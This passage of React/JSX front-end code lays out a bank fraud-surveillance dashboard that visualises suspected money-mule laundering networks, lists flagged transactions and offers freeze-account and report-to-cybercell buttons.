                            <span className="text-[8px] bg-rose-50 text-rose-700 font-black px-2 py-0.5 rounded-full">SURVEILLANCE</span>
                          </div>

                          <div className="space-y-3 overflow-y-auto max-h-[460px] pr-1">
                            <AnimatePresence>
                              {surveillanceAlerts.map((alert) => (
                                <motion.div
                                  key={alert.id}
                                  initial={{ opacity: 0, x: -20, height: 0 }}
                                  animate={{ opacity: 1, x: 0, height: "auto" }}
                                  exit={{ opacity: 0, x: 20, height: 0 }}
                                  className={`p-3.5 rounded-xl border relative overflow-hidden flex flex-col justify-between ${
                                    alert.severity === "Critical" 
                                      ? "bg-rose-50/50 border-rose-200 border-l-4 border-l-rose-500" 
                                      : "bg-amber-50/40 border-amber-200 border-l-4 border-l-amber-500"
                                  }`}
                                >
                                  <div className="flex justify-between items-start">
                                    <span className="text-navy font-black text-[11px] leading-tight">{alert.title}</span>
                                    <span className={`text-[8px] font-black uppercase px-1.5 py-0.5 rounded border leading-none ${
                                      alert.severity === "Critical" ? "bg-rose-100 text-rose-700 border-rose-200" : "bg-amber-100 text-amber-700 border-amber-200"
                                    }`}>
                                      {alert.severity}
                                    </span>
                                  </div>
                                  
                                  <p className="text-[10px] text-slate-600 mt-2 font-medium leading-relaxed">{alert.message}</p>
                                  
                                  <div className="flex justify-between items-center text-[9px] text-mutedText mt-3 font-semibold">
                                    <span>Conduit: <span className="font-mono font-bold text-navy">{alert.account.slice(-5)}</span></span>
                                    <span>{alert.time}</span>
                                  </div>
                                </motion.div>
                              ))}
                            </AnimatePresence>
                          </div>
                        </div>
                      </div>

                      {/* Right: SVG Network / Interactive Visualizer / Live Graph switcher */}
                      <div className="lg:col-span-2 space-y-4">
                        
                        <div className="bg-slate-950 border border-slate-900 rounded-2xl p-6 relative overflow-hidden flex flex-col justify-between min-h-[480px] shadow-2xl">
                          
                          {/* HUD Overlay Header & Graph Switcher */}
                          <div className="absolute top-4 left-4 right-4 z-10 flex justify-between items-start">
                            <div className="flex flex-col text-left">
                              <span className="text-[10px] text-orange font-black uppercase tracking-widest flex items-center">
                                <span className="w-1.5 h-1.5 rounded-full bg-orange mr-1.5 animate-pulse" />
                                {graphViewMode === "map" ? "Interactive Sandbox Topology" : "Live Threat Frequency Ingestion"}
                              </span>
                              <span className="text-white font-extrabold text-sm mt-0.5">
                                {graphViewMode === "map" ? "I4C Laundering Conduit Linkage Map" : "Real-time Scrolling Transaction Ingress Velocity"}
                              </span>
                            </div>
                            
                            <div className="bg-slate-900/90 border border-slate-800 p-0.5 rounded-lg flex space-x-1 text-[9px] font-black pointer-events-auto">
                              <button 
                                onClick={() => setGraphViewMode("map")}
                                className={`px-2.5 py-1 rounded transition-all flex items-center space-x-1 ${graphViewMode === "map" ? "bg-orange text-white" : "text-slate-400 hover:text-white"}`}
                              >
                                <Network className="w-3 h-3" />
                                <span>TOPOLOGY MAP</span>
                              </button>
                              <button 
                                onClick={() => setGraphViewMode("live")}
                                className={`px-2.5 py-1 rounded transition-all flex items-center space-x-1 ${graphViewMode === "live" ? "bg-primary text-white" : "text-slate-400 hover:text-white"}`}
                              >
                                <Activity className="w-3 h-3" />
                                <span>LIVE TELEMETRY GRAPH</span>
                              </button>
                            </div>
                          </div>

                          {/* Dynamic Inspector Overlay Panel (Only in topology map mode) */}
                          {graphViewMode === "map" && (
                            <div className="absolute top-16 right-4 z-10 bg-slate-900/95 border border-slate-800 p-4 rounded-xl text-[11px] text-left text-gray-200 w-64 space-y-2.5 backdrop-blur shadow-2xl">
                              <div className="font-black text-orange border-b border-slate-800 pb-1.5 uppercase tracking-wider flex justify-between items-center select-none">
                                <span>Selected Node Profile</span>
                                <span className="text-[8px] bg-slate-800 text-slate-400 px-1.5 py-0.5 rounded uppercase">Inspect</span>
                              </div>
                              
                              {(() => {
                                const activeNode = inspectedNode || (selectedMuleNode ? {
                                  id: activeMuleNodeId,
                                  type: "mule",
                                  label: `Mule: ${selectedMuleNode.account_number}`,
                                  balance: `₹${selectedMuleNode.amount.toLocaleString('en-IN')}`,
                                  risk_score: selectedMuleNode.risk_score,
                                  occupation: selectedMuleNode.occupation,
                                  region: selectedMuleNode.region,
                                  customer_name: selectedMuleNode.customer_name
                                } : null);

                                if (!activeNode) {
                                  return <p className="text-slate-400 text-[10px] font-medium leading-relaxed">Select any node in the SVG canvas or suspicious registry to review system logs.</p>;
                                }

                                const isNodeFrozen = activeNode.type === "mule" && frozenMules.includes(activeNode.label.replace("Mule: ", ""));

                                return (
                                  <div className="space-y-1.5 font-medium leading-normal text-xs">
                                    <div className="text-slate-400 text-[10px] font-black uppercase">{activeNode.type} Node Details</div>
                                    <div className="text-white font-extrabold text-sm font-mono mt-0.5">{activeNode.label}</div>
                                    
                                    {activeNode.type === "mule" && (
                                      <>
                                        <div>Owner: <span className="text-white font-extrabold">{activeNode.customer_name}</span></div>
                                        <div>Velocity Volume: <span className="text-white font-bold">{activeNode.balance}</span></div>
                                        <div>Risk Probability: <span className="text-rose-400 font-extrabold">{activeNode.risk_score}% High Risk</span></div>
                                        <div>Parameters: <span className="text-slate-300">{activeNode.occupation} ({activeNode.region})</span></div>
                                        <div className="pt-1.5 border-t border-slate-800 flex justify-between items-center">
                                          <span>Embargo Status:</span>
                                          <span className={`px-2 py-0.5 rounded text-[8px] font-black uppercase ${isNodeFrozen ? 'bg-rose-500/20 text-rose-400 border border-rose-500/30' : 'bg-amber-500/20 text-amber-400 border border-amber-500/30'}`}>
                                            {isNodeFrozen ? 'FROZEN LOCK' : 'ACTIVE EMBARGO'}
                                          </span>
                                        </div>
                                      </>
                                    )}

                                    {activeNode.type === "victim" && (
                                      <>
                                        <div>Primary Bank: <span className="text-white font-bold">Bank of India</span></div>
                                        <div>Ingress Balance: <span className="text-sky-400 font-bold">{activeNode.balance}</span></div>
                                        <div>Vulnerability Rating: <span className="text-emerald-400 font-bold">Low ({activeNode.risk_score}%)</span></div>
                                        <p className="text-[9px] text-slate-400 mt-1.5 leading-relaxed">Victim terminal intercepted by dynamic SMS interceptor app mimics. Dispatched alerts to lock exit hops.</p>
                                      </>
                                    )}

                                    {activeNode.type === "cashout" && (
                                      <>
                                        <div>Endpoint Target: <span className="text-white font-bold">{activeNode.label.replace("Exit: ", "")}</span></div>
                                        <div>Exiting Flow Volume: <span className="text-rose-400 font-bold">{activeNode.balance}</span></div>
                                        <div>Regulatory Watch: <span className="text-rose-400 font-extrabold">{activeNode.risk_score}% Severity</span></div>
                                        <p className="text-[9px] text-slate-400 mt-1.5 leading-relaxed">Severe exit point mapped by joint Joint Cyber Crime Portal database. Outflow frozen successfully.</p>
                                      </>
                                    )}
                                  </div>
                                );
                              })()}
                            </div>
                          )}

                          {/* Dynamic Visualizer Body */}
                          <div className="flex-grow flex items-center justify-center relative overflow-hidden select-none min-h-[340px] mt-12">
                            {graphViewMode === "map" ? (
                              <>
                                {/* Sweeping radar scanner line when tracing */}
                                {traceAnimationActive && (
                                  <motion.div 
                                    initial={{ y: -100 }}
                                    animate={{ y: 250 }}
                                    transition={{ repeat: Infinity, duration: 2, ease: "linear" }}
                                    className="absolute top-0 left-0 w-full h-1 bg-gradient-to-r from-transparent via-orange/40 to-transparent pointer-events-none blur-sm z-10"
                                  />
                                )}

                                {/* Canvas HUD Controls overlay */}
                                <div className="absolute bottom-4 left-4 z-10 bg-slate-900/85 border border-slate-800 p-2 rounded-xl flex items-center space-x-3 text-[10px] text-slate-300">
                                  <span className="font-bold uppercase tracking-wider text-[8px] text-slate-500">Zoom / Pan HUD</span>
                                  <div className="flex items-center space-x-1.5">
                                    <button onClick={() => setMuleGraphZoom(prev => Math.max(prev - 0.15, 0.5))} className="px-2 py-0.5 bg-slate-800 hover:bg-slate-700 text-white rounded font-extrabold">-</button>
                                    <span className="font-mono text-[9px] text-orange w-8 text-center">{Math.round(muleGraphZoom * 100)}%</span>
                                    <button onClick={() => setMuleGraphZoom(prev => Math.min(prev + 0.15, 2.5))} className="px-2 py-0.5 bg-slate-800 hover:bg-slate-700 text-white rounded font-extrabold">+</button>
                                  </div>
                                  <button onClick={() => { setMuleGraphZoom(1); setMuleGraphPan({ x: 0, y: 0 }); }} className="px-2 py-0.5 bg-slate-800 hover:bg-slate-700 text-white rounded font-bold uppercase text-[8px]">Reset</button>
                                </div>

                                <svg 
                                  className="w-full h-80 cursor-grab active:cursor-grabbing pointer-events-auto" 
                                  viewBox="0 0 500 300"
                                  onMouseDown={handleGraphMouseDown}
                                  onMouseMove={handleGraphMouseMove}
                                  onMouseUp={handleGraphMouseUp}
                                  onMouseLeave={handleGraphMouseUp}
                                >
                                  
                                  <defs>
                                    <linearGradient id="activeLaunderGrad" x1="0%" y1="0%" x2="100%" y2="0%">
                                      <stop offset="0%" stopColor="#00AEEF" />
                                      <stop offset="50%" stopColor="#F58220" />
                                      <stop offset="100%" stopColor="#EF4444" />
                                    </linearGradient>
                                    <filter id="neonGlow" x="-20%" y="-20%" width="140%" height="140%">
                                      <feGaussianBlur stdDeviation="4" result="blur" />
                                      <feComposite in="SourceGraphic" in2="blur" operator="over" />
                                    </filter>
                                    <style>{`
                                      .flow-line {
                                        stroke-dasharray: 6, 6;
                                        animation: flowAnim 12s linear infinite;
                                      }
                                      .glow-edge {
                                        stroke: url(#activeLaunderGrad);
                                        stroke-width: 3.5;
                                        stroke-dasharray: 8, 8;
                                        animation: moneyFlowAnim 2.5s linear infinite;
                                        filter: drop-shadow(0px 0px 4px rgba(245, 130, 32, 0.7));
                                      }
                                      @keyframes flowAnim {
                                        from { stroke-dashoffset: 160; }
                                        to { stroke-dashoffset: 0; }
                                      }
                                      @keyframes moneyFlowAnim {
                                        from { stroke-dashoffset: 40; }
                                        to { stroke-dashoffset: 0; }
                                      }
                                      @keyframes spinRadar {
                                        from { transform: rotate(0deg); }
                                        to { transform: rotate(360deg); }
                                      }
                                      .radar-sweep {
                                        transform-origin: 250px 150px;
                                        animation: spinRadar 15s linear infinite;
                                      }
                                    `}</style>
                                  </defs>

                                  {/* Fixed Background digital grid network parallax */}
                                  <g opacity="0.08">
                                    {Array.from({ length: 11 }).map((_, i) => (
                                      <line key={`v-${i}`} x1={i * 50} y1="0" x2={i * 50} y2="300" stroke="#FFF" strokeWidth="0.5" />
                                    ))}
                                    {Array.from({ length: 7 }).map((_, i) => (
                                      <line key={`h-${i}`} x1="0" y1={i * 50} x2="500" y2={i * 50} stroke="#FFF" strokeWidth="0.5" />
                                    ))}
                                  </g>

                                  {/* Continuous Sweeping Sonar Arc */}
                                  <line 
                                    x1="250" 
                                    y1="150" 
                                    x2="500" 
                                    y2="150" 
                                    stroke="#00AEEF" 
                                    strokeWidth="1.2" 
                                    opacity="0.16" 
                                    className="radar-sweep"
                                  />
                                  <circle 
                                    cx="250" 
                                    cy="150" 
                                    r="135" 
                                    fill="none" 
                                    stroke="#00AEEF" 
                                    strokeWidth="0.5" 
                                    opacity="0.08" 
                                  />
                                  <circle 
                                    cx="250" 
                                    cy="150" 
                                    r="70" 
                                    fill="none" 
                                    stroke="#00AEEF" 
                                    strokeWidth="0.5" 
                                    opacity="0.05" 
                                  />

                                  {/* Live Telemetry Rippling Waveforms */}
                                  <path 
                                    d={`M 0,285 Q 50,${282 + Math.sin(animationTick * 3) * 8} 100,285 T 200,285 T 300,285 T 400,285 T 500,285`} 
                                    fill="none" 
                                    stroke="#F58220" 
                                    strokeWidth="0.75" 
                                    opacity="0.25" 
                                  />
                                  <path 
                                    d={`M 0,285 Q 50,${285 + Math.cos(animationTick * 2) * 6} 100,285 T 200,285 T 300,285 T 400,285 T 500,285`} 
                                    fill="none" 
                                    stroke="#00AEEF" 
                                    strokeWidth="0.75" 
                                    opacity="0.2" 
                                  />

                                  {/* Master Transform group applying mouse zooms and pans dynamically */}
                                  <g transform={`translate(${muleGraphPan.x}, ${muleGraphPan.y}) scale(${muleGraphZoom})`} transform-origin="250 150">
                                    
                                    {/* Draw connecting edges dynamically */}
                                    {muleData?.graph?.edges?.map((edge, idx) => {
                                      const sourcePos = nodePositions[edge.source];
                                      const targetPos = nodePositions[edge.target];
                                      if (!sourcePos || !targetPos) return null;

                                      const isActiveEdge = edge.source === activeMuleNodeId || edge.target === activeMuleNodeId;

                                      if (isActiveEdge) {
                                        return (
                                          <g key={idx}>
                                            <line 
                                              x1={sourcePos.x} 
                                              y1={sourcePos.y} 
                                              x2={targetPos.x} 
                                              y2={targetPos.y} 
                                              stroke="#F58220" 
                                              strokeWidth="4.5" 
                                              opacity="0.25" 
                                              filter="url(#neonGlow)"
                                            />
                                            <line 
                                              x1={sourcePos.x} 
                                              y1={sourcePos.y} 
                                              x2={targetPos.x} 
                                              y2={targetPos.y} 
                                              className={traceAnimationActive ? "glow-edge" : "flow-line"} 
                                              stroke="url(#activeLaunderGrad)" 
                                              strokeWidth="2.5" 
                                              opacity="0.95"
                                            />
                                          </g>
                                        );
                                      }

                                      return (
                                        <line 
                                          key={idx}
                                          x1={sourcePos.x} 
                                          y1={sourcePos.y} 
                                          x2={targetPos.x} 
                                          y2={targetPos.y} 
                                          stroke="#334155" 
                                          strokeWidth="1" 
                                          opacity="0.15" 
                                          strokeDasharray="4,4"
                                        />
                                      );
                                    })}

                                    {/* Draw dynamic nodes */}
                                    {muleData?.graph?.nodes?.map((node) => {
                                      const pos = nodePositions[node.id];
                                      if (!pos) return null;

                                      const isSelectedMule = node.type === 'mule' && node.label.includes(selectedMuleNode?.account_number);
                                      const isNodeFrozen = node.type === 'mule' && frozenMules.includes(node.label.replace("Mule: ", ""));
                                      const isInspected = inspectedNode?.id === node.id;

                                      let fillCol = colors.accent;
                                      let nodeRadius = 14;

                                      if (node.type === 'mule') {
                                        fillCol = isNodeFrozen ? colors.danger : isSelectedMule ? colors.orange : "#475569";
                                        nodeRadius = isSelectedMule ? 19 : 14;
                                      } else if (node.type === 'cashout') {
                                        fillCol = colors.danger;
                                        nodeRadius = 15;
                                      }

                                      return (
                                        <g 
                                          key={node.id}
                                          className="cursor-pointer"
                                          onClick={(e) => {
                                            e.stopPropagation();
                                            if (node.type === 'mule') {
                                              const fullCandidate = muleData.mule_candidates.find(mc => node.label.includes(mc.account_number));
                                              if (fullCandidate) {
                                                setSelectedMuleNode(fullCandidate);
                                                setInspectedNode(null);
                                                setTraceConsoleLogs([]);
                                              }
                                            } else {
                                              setInspectedNode(node);
                                            }
                                          }}
                                        >
                                          {/* Expanding pulse rings for selected active mule node */}
                                          {isSelectedMule && (
                                            <>
                                              <circle cx={pos.x} cy={pos.y} r="26" fill="none" stroke={colors.orange} strokeWidth="1" opacity="0.4" className="animate-ping" />
                                              <circle cx={pos.x} cy={pos.y} r="33" fill="none" stroke={colors.orange} strokeWidth="0.5" opacity="0.2" />
                                            </>
                                          )}

                                          {/* Highlight ring */}
                                          {isInspected && (
                                            <circle cx={pos.x} cy={pos.y} r={nodeRadius + 6} fill="none" stroke="#FFF" strokeWidth="2" opacity="0.8" />
                                          )}

                                          <circle 
                                            cx={pos.x} 
                                            cy={pos.y} 
                                            r={nodeRadius} 
                                            fill={fillCol} 
                                            stroke="#FFF" 
                                            strokeWidth="2" 
                                            className="transition-transform duration-200 hover:scale-120"
                                          />

                                          <text 
                                            x={pos.x} 
                                            y={pos.y + 3} 
                                            fill="#FFF" 
                                            fontSize="8" 
                                            fontWeight="black" 
                                            textAnchor="middle" 
                                            className="pointer-events-none select-none font-mono"
                                          >
                                            {isNodeFrozen ? '🔒' : node.type === 'victim' ? 'V' : node.type === 'cashout' ? node.label.substring(6, 9).toUpperCase() : 'M'}
                                          </text>

                                          <text 
                                            x={pos.x} 
                                            y={pos.y - (nodeRadius + 6)} 
                                            fill={isSelectedMule || isInspected ? "#FFF" : "#94A3B8"} 
                                            fontSize="8" 
                                            fontWeight={isSelectedMule || isInspected ? "black" : "bold"} 
                                            textAnchor="middle" 
                                            className="pointer-events-none select-none"
                                          >
                                            {node.type === 'victim' ? node.label.replace("Victim: ", "") : node.type === 'cashout' ? node.label.replace("Exit: ", "") : `Mule: ...${node.label.slice(-5)}`}
                                          </text>
                                        </g>
                                      );
                                    })}

                                  </g>
                                </svg>
                              </>
                            ) : (
                              /* Active scrolling AreaChart representing live threat and transaction velocity */
                              <div className="w-full h-72 p-4 pt-10 text-left animate-fade-in pointer-events-auto">
                                <ResponsiveContainer width="100%" height="100%">
                                  <AreaChart data={scrollingTelemetry}>
                                    <defs>
                                      <linearGradient id="liveVolumeGrad" x1="0" y1="0" x2="0" y2="1">
                                        <stop offset="5%" stopColor={colors.accent} stopOpacity={0.4}/>
                                        <stop offset="95%" stopColor={colors.accent} stopOpacity={0}/>
                                      </linearGradient>
                                      <linearGradient id="liveThreatGrad" x1="0" y1="0" x2="0" y2="1">
                                        <stop offset="5%" stopColor={colors.orange} stopOpacity={0.4}/>
                                        <stop offset="95%" stopColor={colors.orange} stopOpacity={0}/>
                                      </linearGradient>
                                    </defs>
                                    <CartesianGrid strokeDasharray="3 3" stroke="#334155" opacity={0.15} />
                                    <XAxis dataKey="time" stroke="#64748B" fontSize={8} />
                                    <YAxis stroke="#64748B" fontSize={8} />
                                    <Tooltip contentStyle={{ backgroundColor: '#0F172A', borderColor: '#334155', color: '#FFF', fontSize: 10 }} />
                                    <Area type="monotone" dataKey="volume" name="Transaction Ingress Velocity (tx/s)" stroke={colors.accent} strokeWidth={2.5} fillOpacity={1} fill="url(#liveVolumeGrad)" />
                                    <Area type="monotone" dataKey="threatLevel" name="Threat Risk Frequency (%)" stroke={colors.orange} strokeWidth={2.5} fillOpacity={1} fill="url(#liveThreatGrad)" />
                                  </AreaChart>
                                </ResponsiveContainer>
                              </div>
                            )}
                          </div>

                          {/* Visual Legend */}
                          <div className="flex justify-between items-center text-[10px] text-slate-400 border-t border-slate-800 pt-3 select-none">
                            <div className="flex space-x-4">
                              <span className="flex items-center"><span className="w-2.5 h-2.5 bg-accent rounded-full mr-1.5" />Victim Ingress</span>
                              <span className="flex items-center"><span className="w-2.5 h-2.5 bg-orange rounded-full mr-1.5" />Active Conduit</span>
                              <span className="flex items-center"><span className="w-2.5 h-2.5 bg-slate-500 rounded-full mr-1.5" />Inactive Mules</span>
                              <span className="flex items-center"><span className="w-2.5 h-2.5 bg-rose-500 rounded-full mr-1.5" />Cashout Points</span>
                            </div>
                            <span className="font-bold tracking-widest text-[9px]">BOI CYBER CELL FORENSICS</span>
                          </div>

                        </div>

                        {/* Interactive Countermeasures Control & Action Toggles */}
                        <div className="grid grid-cols-1 sm:grid-cols-3 gap-4">
                          
                          <button
                            onClick={runMuleFundTrace}
                            disabled={traceAnimationActive || !selectedMuleNode}
                            className="bg-primary hover:bg-primary/95 text-white font-extrabold py-3 px-4 rounded-xl shadow-md transition-all flex items-center justify-center space-x-2 text-xs uppercase disabled:opacity-50"
                          >
                            <Activity className="w-4 h-4" />
                            <span>{traceAnimationActive ? 'Tracing Funds...' : 'Simulate Fund Tracing'}</span>
                          </button>

                          <button
                            onClick={() => handleFreezeMuleAccount(selectedMuleNode?.account_number)}
                            disabled={!selectedMuleNode || isMuleFrozen}
                            className={`font-extrabold py-3 px-4 rounded-xl shadow-md transition-all flex items-center justify-center space-x-2 text-xs uppercase ${
                              isMuleFrozen 
                                ? 'bg-rose-950/40 text-rose-400 border border-rose-500/30 cursor-not-allowed' 
                                : 'bg-orange hover:bg-orange/95 text-white'
                            }`}
                          >
                            <Lock className="w-4 h-4" />
                            <span>{isMuleFrozen ? 'Account Frozen' : 'Freeze Account'}</span>
                          </button>

                          <button
                            onClick={() => handleReportI4C(selectedMuleNode?.account_number)}
                            disabled={!selectedMuleNode}
                            className="bg-slate-800 hover:bg-slate-900 text-gray-200 border border-slate-700 font-extrabold py-3 px-4 rounded-xl shadow-md transition-all flex items-center justify-center space-x-2 text-xs uppercase"
                          >
                            <Send className="w-4 h-4 text-orange" />
                            <span>Report to I4C CyberCell</span>
                          </button>

                        </div>

                      </div>

                    </div>

                    {/* ==================== BOTTOM DATA SURVEILLANCE MATRIX GRID ==================== */}
                    <div className="grid grid-cols-1 lg:grid-cols-3 gap-8 pt-8 border-t border-slate-200">
                      
                      {/* Grid Item 1: SURVEILLANCE TRANSACTION TABLE */}
                      <div className="lg:col-span-1 bg-white border border-slate-200 rounded-2xl p-5 flex flex-col justify-between max-h-[500px] shadow-sm text-left">
                        <div className="space-y-4">
                          
                          {/* Search & Filter Header */}
                          <div className="space-y-3">
                            <div className="flex justify-between items-center">
                              <h3 className="text-xs font-black text-navy uppercase flex items-center">
                                <Server className="w-4.5 h-4.5 text-orange mr-1.5" />
                                Live Transaction Feed
                              </h3>
                              <span className="text-[8px] bg-emerald-50 text-emerald-700 font-black px-1.5 py-0.5 rounded uppercase">ACTIVE</span>
                            </div>

                            <div className="grid grid-cols-2 gap-2">
                              {/* Search */}
                              <input 
                                type="text"
                                placeholder="Search acct/txn..."
                                value={surveillanceSearch}
                                onChange={(e) => setSurveillanceSearch(e.target.value)}
                                className="text-[10px] font-semibold px-2 py-1.5 border border-slate-300 rounded focus:outline-none focus:border-primary w-full pointer-events-auto"
                              />
                              {/* Filter */}
                              <select
                                value={surveillanceFilter}
                                onChange={(e) => setSurveillanceFilter(e.target.value)}
                                className="text-[10px] font-semibold px-2 py-1.5 border border-slate-300 rounded focus:outline-none focus:border-primary bg-white w-full pointer-events-auto"
                              >
                                <option value="ALL">ALL TYPES</option>
                                <option value="UPI">UPI</option>
                                <option value="IMPS">IMPS</option>
                                <option value="NEFT">NEFT</option>
                                <option value="RTGS">RTGS</option>
                              </select>
                            </div>
                          </div>

                          {/* Table Body container */}
                          <div className="overflow-y-auto max-h-[340px] pr-1 border border-slate-100 rounded-lg">
                            <table className="min-w-full text-[10px] font-semibold">
                              <thead>
                                <tr className="bg-slate-50 text-mutedText text-left border-b border-slate-200">
                                  <th className="p-2 border-r border-slate-100">Txn ID</th>
                                  <th className="p-2 border-r border-slate-100">Flow Path</th>
                                  <th className="p-2 text-right border-r border-slate-100">Amount</th>
                                  <th className="p-2 text-center">Risk</th>
                                </tr>
                              </thead>
                              <tbody className="divide-y divide-slate-100">
                                {filteredSurveillanceTxns.map((txn, idx) => {
                                  const isHighRisk = txn.riskScore >= 80;
                                  const isReceiverFrozen = frozenMules.includes(txn.receiver);
                                  return (
                                    <tr 
                                      key={txn.id + idx}
                                      className={`transition-colors leading-relaxed ${
                                        isReceiverFrozen 
                                          ? 'bg-slate-100 text-slate-400 line-through font-normal' 
                                          : isHighRisk 
                                          ? 'bg-rose-50/50 hover:bg-rose-50 text-rose-950 font-bold border-l-2 border-l-rose-500' 
                                          : 'hover:bg-slate-50/50 text-slate-800'
                                      }`}
                                    >
                                      <td className="p-2 font-mono border-r border-slate-100 select-all">{txn.id}</td>
                                      <td className="p-2 border-r border-slate-100">
                                        <div className="flex flex-col font-mono text-[9px]">
                                          <span>S: {txn.sender}</span>
                                          <span className="text-slate-400">R: {txn.receiver.slice(-5)}</span>
                                        </div>
                                      </td>
                                      <td className="p-2 text-right font-mono border-r border-slate-100">₹{txn.amount.toLocaleString('en-IN')}</td>
                                      <td className="p-2 text-center">
                                        <div className="flex items-center justify-center space-x-1">
                                          {isHighRisk && !isReceiverFrozen && (
                                            <span className="w-1.5 h-1.5 bg-rose-500 rounded-full animate-ping" />
                                          )}
                                          <span className={isReceiverFrozen ? 'text-slate-400' : isHighRisk ? 'text-rose-600 font-extrabold' : 'text-slate-600'}>
                                            {txn.riskScore}%
                                          </span>
                                        </div>
                                      </td>
                                    </tr>
                                  );
                                })}
                              </tbody>
                            </table>
                          </div>

                        </div>
                      </div>

                      {/* Grid Item 2: REAL-TIME TIMELINE */}
                      <div className="lg:col-span-1 bg-white border border-slate-200 rounded-2xl p-5 flex flex-col justify-between max-h-[500px] shadow-sm text-left">
                        <div className="space-y-4">
                          
                          <div className="flex justify-between items-center border-b border-slate-100 pb-3">
                            <h3 className="text-xs font-black text-navy uppercase flex items-center">
                              <TrendingUp className="w-4.5 h-4.5 text-orange mr-1.5" />
                              Surveillance timeline log
                            </h3>
                            <span className="text-[8px] bg-slate-100 text-slate-500 font-bold px-1.5 py-0.5 rounded font-mono">LIVE</span>
                          </div>

                          <div className="overflow-y-auto max-h-[380px] pr-1 space-y-3.5 relative pl-4 border-l border-slate-200">
                            {surveillanceTimeline.map((item, idx) => {
                              let typeColor = "bg-primary";
                              if (item.type === "ALERT") typeColor = "bg-orange animate-pulse";
                              else if (item.type === "DETECTION") typeColor = "bg-rose-500";

                              return (
                                <motion.div 
                                  key={item.id + idx}
                                  initial={{ opacity: 0, y: -10 }}
                                  animate={{ opacity: 1, y: 0 }}
                                  className="text-[10px] space-y-1 relative"
                                >
                                  {/* Bullet dot */}
                                  <span className={`absolute -left-[20.5px] top-1.5 w-2 h-2 rounded-full border border-white ${typeColor}`} />
                                  
                                  <div className="flex justify-between items-center">
                                    <span className="font-black text-navy uppercase tracking-wider">{item.title}</span>
                                    <span className="text-[8px] text-mutedText font-mono">{item.timestamp}</span>
                                  </div>
                                  
                                  <div className="text-[9px] text-mutedText font-semibold font-mono">
                                    Conduit ID: ...{item.account?.slice(-5)}
                                  </div>
                                  
                                  <p className="text-[9px] text-slate-500 leading-normal">{item.detail}</p>
                                </motion.div>
                              );
                            })}
                          </div>

                        </div>
                      </div>

                      {/* Grid Item 3: RECHARTS STREAMS PANEL */}
                      <div className="lg:col-span-1 bg-white border border-slate-200 rounded-2xl p-5 flex flex-col justify-between max-h-[500px] shadow-sm text-left">
                        <div className="space-y-4">
                          
                          <div className="flex justify-between items-center border-b border-slate-100 pb-2">
                            <h3 className="text-xs font-black text-navy uppercase">Surveillance Analytics</h3>
                            
                            {/* Tabs */}
                            <div className="bg-slate-100 p-0.5 rounded-lg border border-slate-200 flex space-x-0.5 text-[8px] font-black">
                              <button 
                                onClick={() => setSurveillanceChartTab("trend")}
                                className={`px-1.5 py-1 rounded transition-all ${surveillanceChartTab === "trend" ? "bg-white text-navy shadow-sm" : "text-slate-500"}`}
                              >
                                TRENDS
                              </button>
                              <button 
                                onClick={() => setSurveillanceChartTab("channels")}
                                className={`px-1.5 py-1 rounded transition-all ${surveillanceChartTab === "channels" ? "bg-white text-navy shadow-sm" : "text-slate-500"}`}
                              >
                                CHANNELS
                              </button>
                              <button 
                                onClick={() => setSurveillanceChartTab("types")}
                                className={`px-1.5 py-1 rounded transition-all ${surveillanceChartTab === "types" ? "bg-white text-navy shadow-sm" : "text-slate-500"}`}
                              >
                                TYPES
                              </button>
                            </div>
                          </div>

                          <div className="h-64 flex items-center justify-center bg-slate-50 rounded-xl p-2 border border-slate-100">
                            
                            {surveillanceChartTab === "trend" && (
                              <ResponsiveContainer width="100%" height="100%">
                                <LineChart data={surveillanceTransactions.slice().reverse().map(t => ({ name: t.timestamp.split(" ")[0], risk: t.riskScore }))}>
                                  <CartesianGrid strokeDasharray="3 3" stroke="#F1F5F9" />
                                  <XAxis dataKey="name" stroke="#94A3B8" fontSize={8} />
                                  <YAxis domain={[0, 100]} stroke="#94A3B8" fontSize={8} />
                                  <Tooltip />
                                  <Line type="monotone" dataKey="risk" stroke={colors.orange} strokeWidth={2} dot={{ r: 2 }} activeDot={{ r: 4 }} />
                                </LineChart>
                              </ResponsiveContainer>
                            )}

                            {surveillanceChartTab === "channels" && selectedMuleNode && (
                              <ResponsiveContainer width="100%" height="100%">
                                <BarChart 
                                  data={[
                                    { name: "Crypto", value: selectedMuleNode.region === "Metro" ? 50 : selectedMuleNode.region === "Rural" ? 15 : 35 },
                                    { name: "UPI QR", value: selectedMuleNode.region === "Metro" ? 30 : selectedMuleNode.region === "Rural" ? 20 : 45 },
                                    { name: "ATM Hub", value: selectedMuleNode.region === "Metro" ? 20 : selectedMuleNode.region === "Rural" ? 65 : 20 }
                                  ]}
                                >
                                  <CartesianGrid strokeDasharray="3 3" stroke="#F1F5F9" />
                                  <XAxis dataKey="name" stroke="#94A3B8" fontSize={8} />
                                  <YAxis stroke="#94A3B8" fontSize={8} />
                                  <Tooltip />
                                  <Bar dataKey="value" fill={colors.primary} radius={[4, 4, 0, 0]}>
                                    <Cell fill={colors.accent} />
                                    <Cell fill={colors.orange} />
                                    <Cell fill={colors.danger} />
                                  </Bar>
                                </BarChart>
                              </ResponsiveContainer>
                            )}

                            {surveillanceChartTab === "types" && (
                              <ResponsiveContainer width="100%" height="100%">
                                <PieChart>
                                  <Pie
                                    data={pieData}
                                    cx="50%"
                                    cy="50%"
                                    innerRadius={45}
                                    outerRadius={65}
                                    paddingAngle={3}
                                    dataKey="value"
                                  >
                                    {pieData.map((entry, index) => (
                                      <Cell key={`cell-${index}`} fill={CHART_COLORS[index % CHART_COLORS.length]} />
                                    ))}
                                  </Pie>
                                  <Tooltip />
                                  <Legend verticalAlign="bottom" height={36} iconSize={6} iconType="circle" wrapperStyle={{ fontSize: '8px' }} />
                                </PieChart>
                              </ResponsiveContainer>
                            )}

                          </div>

                          <div className="bg-slate-50 p-3 rounded-lg text-[9px] text-mutedText font-semibold leading-relaxed border border-slate-100">
                            {surveillanceChartTab === "trend" && "Monitoring AI risk score fluctuations across incoming retail net-banking transfers in real time."}
                            {surveillanceChartTab === "channels" && `Exposing downstream exit channel split for selected conduit account ${selectedMuleNode?.account_number}.`}
                            {surveillanceChartTab === "types" && "Chronological transaction protocols distribution in mapping cashout conduit clusters."}
                          </div>

                        </div>
                      </div>

                    </div>

                  </div>
                );
              })()}
            {activeTab === 'compliance' && (
              <div className="max-w-7xl mx-auto py-10 px-6 space-y-8 text-left">
                
                <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-6">
                  <div className="border-b border-slate-100 pb-4">
                    <h2 className="text-2xl font-black text-navy">Built for Indian Banking Compliance</h2>
